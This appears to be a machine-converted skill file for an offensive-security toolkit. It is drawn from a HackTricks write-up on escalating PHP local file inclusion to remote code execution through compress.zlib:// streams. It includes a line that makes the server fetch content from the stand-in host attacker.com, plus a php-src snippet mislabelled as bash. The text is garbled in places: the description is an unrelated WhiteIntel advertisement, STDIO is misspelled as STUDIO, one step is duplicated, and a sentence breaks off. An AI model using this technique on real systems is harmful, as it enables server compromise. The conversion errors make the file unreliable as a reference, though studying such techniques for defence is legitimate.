---
id: challenge-lfi2rce-via-compress-zlib-php-stream-prefer-studio-path-disclosure-eb03ea
name: LFI2RCE Via compress.zlib + PHP\ STREAM\ PREFER\ STUDIO + Path Disclosure
description: WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}
category: web
triggers: [lfi2rce via compress.zlib + php stream prefer studio + path , lfi, unknown, lfi2rce, compress.zlib, php, stream, prefer, studio, path]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-cf106dca5be5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# LFI2RCE Via compress.zlib + PHP\ STREAM\ PREFER\ STUDIO + Path Disclosure

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-cf106dca5be5.json` (`TECH-B9257F0D99FBFAD6`)
**Source validation:** `imported`

## When to use

- LFI2RCE Via compress.zlib + PHP\ STREAM\ PREFER\ STUDIO + Path Disclosure
- lfi
- Unknown

## Steps

### 1. `compress.zlib://` and `PHP_STREAM_PREFER_STDIO`

A file opened using the protocol compress.zlib:// with the flag PHP_STREAM_PREFER_STDIO can continue writing data that arrives to the connection later to the same file. This means that a call such as: Will send a request asking for http://attacker.com/file, then the server might respond the request with a valid HTTP response, keep the connection open, and send extra data some time later that will be also written into the file. You can see that info in this part of the php-src code in main/stream

```bash
file_get_contents("compress.zlib://http://attacker.com/file")
```

### 2. `compress.zlib://` and `PHP_STREAM_PREFER_STDIO` (command 2)

A file opened using the protocol compress.zlib:// with the flag PHP_STREAM_PREFER_STDIO can continue writing data that arrives to the connection later to the same file. This means that a call such as: Will send a request asking for http://attacker.com/file, then the server might respond the request with a valid HTTP response, keep the connection open, and send extra data some time later that will be also written into the file. You can see that info in this part of the php-src code in main/stream

```bash
/* Use a tmpfile and copy the old streams contents into it */

    if (flags & PHP_STREAM_PREFER_STDIO) {
        *newstream = php_stream_fopen_tmpfile();
    } else {
        *newstream = php_stream_temp_new();
    }
```

## Placeholders to review

`PHP_STREAM_PREFER_STDIO`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
